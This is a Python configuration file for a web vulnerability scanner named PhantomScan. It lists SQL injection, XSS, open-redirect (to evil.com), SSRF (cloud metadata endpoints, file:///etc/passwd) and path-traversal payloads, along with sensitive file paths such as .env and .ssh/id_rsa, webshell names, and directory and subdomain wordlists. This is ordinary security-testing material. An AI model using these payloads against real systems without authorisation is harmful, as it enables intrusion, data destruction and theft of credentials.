# =============================================================================
#  PhantomScan — Configuration: Payloads, Wordlists, Constants
# =============================================================================

# ── Tool Identity ─────────────────────────────────────────────────────────────
TOOL_NAME    = "PhantomScan"
TOOL_VERSION = "1.0.0"
TOOL_AUTHOR  = "PhantomScan Security"

# ── Network Defaults ──────────────────────────────────────────────────────────
DEFAULT_TIMEOUT  = 10    # seconds per HTTP request
DEFAULT_THREADS  = 10    # concurrent workers
USER_AGENT       = (
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)
MAX_CRAWL_PAGES  = 30    # max pages to crawl

# ── Common Ports ─────────────────────────────────────────────────────────────
COMMON_PORTS = [
    21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143,
    443, 445, 993, 995, 1723, 3306, 3389, 5900, 8080,
    8443, 8888, 9200, 9300, 27017, 6379, 5432, 1521,
    2375, 2376, 4848, 7001, 7002, 8161, 61616, 4444,
    5000, 5001, 5601, 6443, 10250, 10255, 8500, 4369,
]

# ── SQL Injection Payloads ────────────────────────────────────────────────────
SQLI_PAYLOADS = [
    "'",
    "''",
    "`",
    "\"",
    "1' OR '1'='1",
    "1' OR '1'='1'--",
    "1' OR '1'='1'/*",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "admin'--",
    "1; DROP TABLE users--",
    "1 UNION SELECT null--",
    "1 UNION SELECT null,null--",
    "1' AND SLEEP(2)--",
    "1; WAITFOR DELAY '0:0:2'--",
    "\" OR \"\"=\"",
    "\" OR 1=1--",
    "') OR ('1'='1",
]

SQLI_ERRORS = [
    "sql syntax",
    "mysql_fetch",
    "unclosed quotation",
    "quoted string not properly terminated",
    "syntax error",
    "ORA-",
    "PG::",
    "Warning: mysql",
    "SQLSTATE",
    "Microsoft OLE DB",
    "ODBC SQL Server",
    "SQLite3::",
    "pg_query()",
    "PostgreSQL",
    "supplied argument is not a valid MySQL",
    "You have an error in your SQL syntax",
    "Division by zero",
    "Invalid query",
    "DB2 SQL error",
    "SQLSyntaxErrorException",
]

# ── XSS Payloads ─────────────────────────────────────────────────────────────
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "'\"><script>alert(1)</script>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "\"'><img src=x onerror=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>",
    "';alert(1)//",
    "\"><img src=1 onerror=alert(1)>",
]

XSS_MARKER = "phantomscanXSS9"
XSS_DETECT_PAYLOAD = f"<script>alert('{XSS_MARKER}')</script>"

# ── Open Redirect Payloads ────────────────────────────────────────────────────
REDIRECT_PARAMS = [
    "redirect", "url", "next", "return", "returnUrl", "return_url",
    "goto", "dest", "destination", "target", "link", "to", "out",
    "redir", "redirect_uri", "redirect_url", "from", "back", "continue",
]

REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "https://google.com",
    "//google.com",
    r"https:\/\/evil.com",
    "/%09/evil.com",
    "https://evil.com%23@expected.com",
]

# ── Security Headers ──────────────────────────────────────────────────────────
SECURITY_HEADERS = {
    "Strict-Transport-Security": {
        "description": "HTTP Strict Transport Security (HSTS)",
        "remediation": "Add: Strict-Transport-Security: max-age=31536000; includeSubDomains; preload",
        "severity": "High",
    },
    "X-Frame-Options": {
        "description": "Clickjacking protection header",
        "remediation": "Add: X-Frame-Options: DENY  or  SAMEORIGIN",
        "severity": "Medium",
    },
    "X-Content-Type-Options": {
        "description": "MIME-type sniffing protection",
        "remediation": "Add: X-Content-Type-Options: nosniff",
        "severity": "Low",
    },
    "Content-Security-Policy": {
        "description": "Content Security Policy (CSP)",
        "remediation": "Define a strict CSP policy. Example: Content-Security-Policy: default-src 'self'",
        "severity": "High",
    },
    "X-XSS-Protection": {
        "description": "Legacy XSS filter header",
        "remediation": "Add: X-XSS-Protection: 1; mode=block",
        "severity": "Low",
    },
    "Referrer-Policy": {
        "description": "Referrer information control",
        "remediation": "Add: Referrer-Policy: strict-origin-when-cross-origin",
        "severity": "Low",
    },
    "Permissions-Policy": {
        "description": "Browser feature permissions control",
        "remediation": "Add: Permissions-Policy: geolocation=(), microphone=(), camera=()",
        "severity": "Low",
    },
}

# ── SSRF Test Targets ─────────────────────────────────────────────────────────
SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://localhost",
    "http://0.0.0.0",
    "http://[::1]",
    "http://169.254.169.254",                       # AWS metadata
    "http://169.254.169.254/latest/meta-data/",
    "http://metadata.google.internal",              # GCP metadata
    "http://100.100.100.200/latest/meta-data/",     # Alibaba metadata
    "http://192.168.0.1",
    "http://10.0.0.1",
    "file:///etc/passwd",
    "dict://127.0.0.1:11211/stats",
]

SSRF_PARAMS = [
    "url", "uri", "link", "src", "source", "href", "path", "file",
    "img", "image", "load", "fetch", "open", "request", "proxy",
    "target", "dest", "destination", "remote", "host", "site",
]

# ── LFI Test Targets ──────────────────────────────────────────────────────────
LFI_PAYLOADS = [
    "../../../etc/passwd",
    "../../etc/passwd"
    "../../../../../../../../../../etc/passwd",
    "/etc/passwd",
    "....//....//....//....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "c:\\windows\\win.ini",
    "..\\..\\..\\..\\..\\..\\..\\..\\windows\\win.ini",
]

LFI_PARAMS = [
    "file", "path", "doc", "folder", "dir", "document", "template", "pg",
    "pdf", "style", "page", "include", "layout", "content", "lang"
]

# ── Sensitive File Paths ──────────────────────────────────────────────────────
SENSITIVE_FILES = [
    ".env",
    ".env.local",
    ".env.production",
    ".env.backup",
    ".git/config",
    ".git/HEAD",
    ".htaccess",
    ".htpasswd",
    "web.config",
    "wp-config.php",
    "config.php",
    "database.yml",
    "settings.py",
    "secrets.yml",
    "backup.zip",
    "backup.tar.gz",
    "backup.sql",
    "dump.sql",
    "db.sql",
    "admin.zip",
    "site.tar.gz",
    "phpinfo.php",
    "info.php",
    "test.php",
    "debug.php",
    "server-status",
    "server-info",
    "robots.txt",
    "sitemap.xml",
    "crossdomain.xml",
    "clientaccesspolicy.xml",
    "CHANGELOG",
    "CHANGELOG.md",
    "README.md",
    "composer.json",
    "package.json",
    "yarn.lock",
    "Dockerfile",
    "docker-compose.yml",
    ".DS_Store",
    "thumbs.db",
    ".bash_history",
    ".ssh/id_rsa",
    "id_rsa",
    "private.key",
    "certificate.pem",
]

# ── Built-in Directory Wordlist (used if wordlists/dirs.txt missing) ──────────
BUILTIN_DIRS = [
    "admin", "administrator", "login", "wp-admin", "dashboard", "panel",
    "phpmyadmin", "pma", "mysql", "db", "database", "backup", "backups",
    "api", "api/v1", "api/v2", "swagger", "swagger-ui", "graphql",
    "config", "configuration", "conf", "settings", "setup",
    "test", "tests", "testing", "dev", "development", "staging",
    "old", "bak", "temp", "tmp", "upload", "uploads", "files", "media",
    "images", "img", "assets", "static", "public", "private",
    "include", "includes", "lib", "library", "vendor", "node_modules",
    "src", "source", "app", "application", "web", "www",
    "cgi-bin", "scripts", "shell", "cmd", "exec", "console",
    "user", "users", "account", "accounts", "profile", "profiles",
    "register", "signup", "signin", "logout", "auth", "oauth",
    "reset", "forgot", "password", "passwd", "credentials",
    "mail", "email", "inbox", "smtp", "webmail",
    "log", "logs", "error", "errors", "debug", "trace",
    "monitor", "metrics", "health", "status", "server-status",
    "info", "phpinfo", "readme", "changelog",
    "wp-content", "wp-includes", "wp-login.php",
    "joomla", "drupal", "magento", "prestashop",
    "jenkins", "gitlab", "bitbucket", "sonar", "jira",
    "kibana", "grafana", "prometheus", "elastic",
    "shell.php", "cmd.php", "webshell.php", "c99.php", "r57.php",
    ".git", ".svn", ".hg", ".env", ".htaccess",
    "robots.txt", "sitemap.xml", "crossdomain.xml",
    "500", "403", "404", "error404", "maintenance",
    "download", "downloads", "report", "reports", "export",
    "payment", "checkout", "cart", "shop", "store",
    "support", "help", "docs", "documentation", "wiki",
]

# ── Built-in Subdomain Wordlist ───────────────────────────────────────────────
BUILTIN_SUBDOMAINS = [
    "www", "mail", "ftp", "localhost", "webmail", "smtp", "pop",
    "ns1", "ns2", "dns", "dns1", "dns2", "mx", "mx1", "mx2",
    "admin", "administrator", "blog", "forum", "shop", "store",
    "dev", "development", "staging", "test", "testing", "qa",
    "uat", "sandbox", "demo", "beta", "alpha", "pre",
    "api", "api2", "gateway", "app", "apps", "mobile",
    "portal", "dashboard", "panel", "control", "cpanel",
    "vpn", "remote", "ssh", "rdp", "proxy", "cdn",
    "static", "assets", "media", "img", "images", "files",
    "upload", "uploads", "download", "downloads", "backup",
    "db", "database", "mysql", "pgsql", "mongo", "redis",
    "phpmyadmin", "pma", "adminer", "kibana", "grafana",
    "jenkins", "gitlab", "jira", "confluence", "sonar",
    "wiki", "docs", "help", "support", "ticket",
    "email", "webmail", "smtp", "pop3", "imap",
    "secure", "ssl", "tls", "auth", "login", "sso",
    "git", "svn", "repo", "code", "build", "ci", "cd",
    "monitor", "metrics", "health", "status", "logs",
    "old", "legacy", "deprecated", "backup2", "mirror",
    "news", "blog2", "events", "jobs", "careers",
    "payment", "billing", "invoice", "account",
    "internal", "intranet", "corp", "office", "lan",
]

# ── DNS Record Types ──────────────────────────────────────────────────────────
DNS_RECORD_TYPES = ["A", "AAAA", "MX", "NS", "TXT", "CNAME", "SOA"]

# ── Risk Scoring Weights ──────────────────────────────────────────────────────
RISK_WEIGHTS = {
    "Critical": 40,
    "High":     20,
    "Medium":   5,
    "Low":      1,
    "Info":     0,
}

RISK_THRESHOLDS = {
    "Critical": 60,
    "High":     30,
    "Medium":   10,
    "Low":      0,
}
